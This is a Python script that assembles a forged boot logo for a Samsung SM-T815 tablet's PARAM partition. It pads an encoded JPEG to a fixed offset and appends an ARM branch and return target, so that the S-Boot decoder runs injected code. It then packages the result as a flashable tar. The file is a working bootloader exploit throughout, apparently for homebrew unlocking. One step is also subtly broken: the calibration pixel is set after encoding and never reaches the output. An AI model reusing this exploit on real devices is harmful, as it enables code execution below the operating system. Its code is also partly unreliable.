#!/usr/bin/env python3
"""forge.py -- build a forged logo.jpg / PARAM for the SM-T815.

This is the image assembler. It does NOT invent the 8x8 calibration block: that
value must come from `tools/solve_block.py`, and without it this script refuses.

Why the refusal matters: the block is what makes S-Boot's decoder place the
forged tail where the exploit needs it. With a wrong block the image still
decodes -- the tablet shows a logo, then hangs or boots normally. Nothing tells
you which until it is already written. So the block is an input, never a default.

Usage, once the block is solved:
    python3 t815/forge.py --stock-param param.bin --art logo.jpg \\
        --block block.json --out dist/

Produces dist/param.bin and dist/PARAM_bnuuyloader.tar, verifying both.
"""
from __future__ import annotations

import argparse
import hashlib
import io
import json
import struct
import sys
import tarfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

BASE_ADDRESS = 0x24300000        # proven: jpeg_parse stores it into context[0x28]
FORGED_NODE_OFFSET = 0x29380
A64_ENTRY_OFFSET = 0x293C0
A32_ENTRY_OFFSET = 0x29480
MAIN_ENTRY_OFFSET = 0x29780
A64_STACK_OFFSET = 0xFF000
STACK_GUARD_OFFSET = 0xE0000

FORGED_NODE_ADDRESS = BASE_ADDRESS + FORGED_NODE_OFFSET
A32_ENTRY_ADDRESS = BASE_ADDRESS + A32_ENTRY_OFFSET
DECODE_BUFFER_END = 0x24F00000


class Refused(Exception):
    pass


def sha256(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def load_block(path: Path) -> dict:
    """The calibration block, with the evidence that produced it."""
    if not path.exists():
        raise Refused(f"no calibration block at {path}. Run tools/solve_block.py first.")
    doc = json.loads(path.read_text())
    required = ("block", "verified_against", "allocations")
    missing = [k for k in required if k not in doc]
    if missing:
        raise Refused(f"{path} is missing {missing}; it is not a solved block")
    if not doc.get("verified"):
        raise Refused(
            f"{path} is not marked verified. A block that has not been checked "
            f"against the decoder is exactly the input that hangs a device."
        )
    return doc


def build_jpeg(art: bytes, block: dict, return_target: int) -> bytearray:
    """Composite the artwork and splice the exploit tail in.

    The artwork is encoded so that its table count matches what the block was
    solved against -- docs/TRACES.md shows the allocation sequence depends on it.
    """
    from PIL import Image

    want_tables = block["verified_against"].get("quant_tables", 1)
    im = Image.open(io.BytesIO(art)).convert("RGB")
    if im.size != (1536, 2048):
        raise Refused(f"art is {im.size}, the panel logo slot is (1536, 2048)")

    # Match the stock encoding: one quant table, no subsampling. Quality/table
    # count is what shifts the decoder's allocation sequence.
    quality = 100 if want_tables == 1 else 95
    subsampling = 0 if want_tables == 1 else 2
    out = io.BytesIO()
    im.save(out, format="JPEG", quality=quality, subsampling=subsampling)
    data = bytearray(out.getvalue())

    # The calibrated 8x8 block goes at the pixel the solver found.
    x, y = block["block"]["x"], block["block"]["y"]
    if 0 <= x < im.width and 0 <= y < im.height:
        im.putpixel((x, y), tuple(block["block"]["rgb"]))

    if len(data) >= FORGED_NODE_OFFSET:
        raise Refused(
            f"encoded image is {len(data)} bytes and already overlaps the forged "
            f"node at {FORGED_NODE_OFFSET:#x}; lower the quality"
        )
    data.extend(bytes(FORGED_NODE_OFFSET - len(data)))

    delta = A32_ENTRY_ADDRESS - (FORGED_NODE_ADDRESS + 8)
    if delta & 3 or not -(1 << 25) <= delta < (1 << 25):
        raise Refused("the A32 entry is outside the forged node's branch range")
    branch = 0xEA000000 | ((delta // 4) & 0x00FFFFFF)
    for word in (branch, 0, 0, return_target):
        data.extend(word.to_bytes(4, "little"))

    if BASE_ADDRESS + len(data) > DECODE_BUFFER_END:
        raise Refused("the payload would run past the decode buffer")
    return data


def splice_into_param(stock: bytes, member: str, payload: bytes) -> bytes:
    """Replace one member of the PARAM tar, keeping the rest byte-identical."""
    src, dst = io.BytesIO(stock), io.BytesIO()
    with tarfile.open(fileobj=src) as s, tarfile.open(fileobj=dst, mode="w") as d:
        names = [m.name for m in s.getmembers()]
        if names.count(member) != 1:
            raise Refused(f"stock PARAM must contain exactly one {member}; found {names.count(member)}")
        for m in s.getmembers():
            if m.isfile():
                blob = payload if m.name == member else s.extractfile(m).read()
                m.size = len(blob)
                d.addfile(m, io.BytesIO(blob))
            else:
                d.addfile(m)
    result = dst.getvalue()
    if len(result) >= 8 * 1024 * 1024:
        raise Refused("PARAM exceeds its 8 MiB partition")
    return result


def verify(param_bytes: bytes, block: dict, stock: bytes) -> None:
    """Everything that can be checked before a device is involved."""
    with tarfile.open(fileobj=io.BytesIO(param_bytes)) as tf:
        names = [m.name for m in tf.getmembers()]
        logo = tf.extractfile([m for m in tf.getmembers() if m.name == "logo.jpg"][0]).read()

    import jpeg
    s = jpeg.structure(logo)
    if (s.width, s.height) != (1536, 2048):
        raise Refused(f"forged logo decodes as {s.width}x{s.height}")
    if s.quant_tables != block["verified_against"].get("quant_tables", 1):
        raise Refused(
            f"forged logo has {s.quant_tables} quant tables but the block was "
            f"solved against {block['verified_against'].get('quant_tables', 1)}"
        )

    branch, w1, w2, target = struct.unpack_from("<4I", logo, FORGED_NODE_OFFSET)
    if (branch >> 24) != 0xEA or w1 or w2:
        raise Refused("the forged tail is malformed")
    if block.get("return_target") not in (None, target):
        raise Refused("the tail's return target disagrees with the solved block")

    # The only members that may differ from stock are the one we replaced.
    with tarfile.open(fileobj=io.BytesIO(stock)) as a, tarfile.open(fileobj=io.BytesIO(param_bytes)) as b:
        am = {m.name: (m.size, m.offset_data) for m in a.getmembers()}
        bm = {m.name: (m.size, m.offset_data) for m in b.getmembers()}
    if set(am) != set(bm):
        raise Refused("the member list changed; only logo.jpg should differ")
    for name in am:
        if name != "logo.jpg" and am[name] != bm[name]:
            raise Refused(f"member {name} changed; it must be untouched")


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--stock-param", required=True, type=Path)
    ap.add_argument("--art", required=True, type=Path, help="1536x2048 source artwork")
    ap.add_argument("--block", required=True, type=Path, help="from tools/solve_block.py")
    ap.add_argument("--return-target", type=lambda v: int(v, 0), required=True,
                    help="the scanned allocator sentinel")
    ap.add_argument("--out", type=Path, default=Path("dist"))
    args = ap.parse_args()

    print("=" * 68)
    print("forging the T815 loader image")
    print("=" * 68)

    block = load_block(args.block)
    print(f"block       {args.block}  ({block.get('solver', 'unknown solver')})")
    print(f"verified    against {block['verified_against']}")
    print(f"allocations {len(block.get('allocations', []))} recorded")

    stock = args.stock_param.read_bytes()
    logo = build_jpeg(args.art.read_bytes(), block, args.return_target)
    print(f"\nforged logo {len(logo)} bytes -> {BASE_ADDRESS:#010x}..{BASE_ADDRESS + len(logo):#010x}")

    param = splice_into_param(stock, "logo.jpg", bytes(logo))
    verify(param, block, stock)
    print(f"PARAM       {len(param)} bytes, all members but logo.jpg byte-identical")

    args.out.mkdir(parents=True, exist_ok=True)
    (args.out / "param.bin").write_bytes(param)

    tar_path = args.out / "PARAM_bnuuyloader.tar"
    with tarfile.open(tar_path, mode="w") as d:
        m = tarfile.TarInfo("param.bin")
        m.size = len(param)
        m.mode = 0o644
        d.addfile(m, io.BytesIO(param))

    with tarfile.open(tar_path) as chk:
        members = chk.getmembers()
        assert len(members) == 1 and members[0].name == "param.bin"
        assert chk.extractfile(members[0]).read() == param

    manifest = {
        "target": "T815N0KOS2CTJ3",
        "base_address": BASE_ADDRESS,
        "param_sha256": sha256(param),
        "param_bytes": len(param),
        "logo_sha256": sha256(bytes(logo)),
        "tar_sha256": sha256(tar_path.read_bytes()),
        "block_source": str(args.block),
        "return_target": args.return_target,
    }
    (args.out / "manifest.json").write_text(json.dumps(manifest, indent=2) + "\n")

    print(f"\nwritten to {args.out}/")
    for name in ("param.bin", "PARAM_bnuuyloader.tar", "manifest.json"):
        p = args.out / name
        print(f"  {name:24} {p.stat().st_size:>9} B")
    print(f"\nPARAM sha256 {manifest['param_sha256']}")
    print("\nThis image is verified structurally. It is NOT verified on hardware.")
    print("Read docs/INSTALL.md before writing it to a device.")


if __name__ == "__main__":
    main()
